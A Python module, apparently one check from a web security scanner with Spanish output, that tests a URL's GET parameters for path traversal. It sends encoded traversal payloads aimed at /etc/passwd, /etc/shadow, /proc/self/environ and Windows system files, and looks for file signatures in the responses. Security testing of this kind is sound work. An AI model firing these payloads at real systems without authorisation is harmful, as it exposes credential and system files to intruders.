import httpx
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse, quote

UNIX_SIGS = ["root:x:0:", "root:!:", "/bin/bash", "/bin/sh", "daemon:", "nobody:"]
WIN_SIGS  = ["[extensions]", "[fonts]", "for 16-bit app support", "[mci extensions]"]
PATH_SIGS = ["/var/www", "/etc/", "/home/", "/usr/", "c:\\windows", "c:\\inetpub"]


def make_payloads(depth: int):
    traversal = "../" * depth
    traversal_enc = "%2e%2e%2f" * depth
    traversal_dbl = "%252e%252e%252f" * depth

    return [
        (traversal + "etc/passwd",          "traversal Linux clásico"),
        (traversal + "etc/shadow",          "shadow Unix"),
        (traversal + "proc/self/environ",   "variables de entorno del proceso"),
        (traversal + "windows/win.ini",     "traversal Windows clásico"),
        (traversal + "windows/system32/drivers/etc/hosts", "hosts Windows"),
        (traversal_enc + "etc/passwd",      "URL-encoded simple"),
        (traversal_dbl + "etc/passwd",      "doble URL-encoded"),
        ("....//....//....//etc/passwd",    "bypass con ....//"),
        ("..%00/..%00/etc/passwd",          "null byte traversal"),
        ("%2F..%2F..%2Fetc%2Fpasswd",       "/ encoded"),
    ]


async def run(url: str, depth: int = 4):
    yield "info", f"Probando Path Traversal en parámetros de {url}..."
    yield "info", f"Profundidad configurada: {depth} niveles (../)"

    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)

    if not params:
        yield "warn", "No se detectaron parámetros GET en la URL."
        yield "info", "Prueba con: https://ejemplo.com/file?path=docs o ?page=index"
        return

    yield "info", f"Parámetros encontrados: {list(params.keys())}"
    payloads = make_payloads(depth)
    found = 0

    async with httpx.AsyncClient(timeout=10, follow_redirects=True) as client:
        for param in params:
            yield "info", f"--- Probando parámetro: {param} ---"
            for payload, desc in payloads:
                test_params = {k: v[0] for k, v in params.items()}
                test_params[param] = payload
                test_url = urlunparse(parsed._replace(query=urlencode(test_params)))

                try:
                    r = await client.get(test_url)
                except Exception:
                    continue

                body = r.text.lower()

                unix_hit = next((s for s in UNIX_SIGS if s in body), None)
                win_hit  = next((s for s in WIN_SIGS  if s.lower() in body), None)
                path_hit = next((s for s in PATH_SIGS if s in body), None)

                if unix_hit:
                    yield "fail", f"PATH TRAVERSAL [{desc}]: firma Unix '{unix_hit}' encontrada."
                    found += 1
                elif win_hit:
                    yield "fail", f"PATH TRAVERSAL [{desc}]: firma Windows '{win_hit}' encontrada."
                    found += 1
                elif path_hit:
                    yield "warn", f"[{desc}]: posible ruta del sistema '{path_hit}' en respuesta."

    if found == 0:
        yield "pass", "No se detectaron firmas de archivos del sistema en las respuestas."
    else:
        yield "fail", f"{found} payload(s) de Path Traversal con resultado positivo."
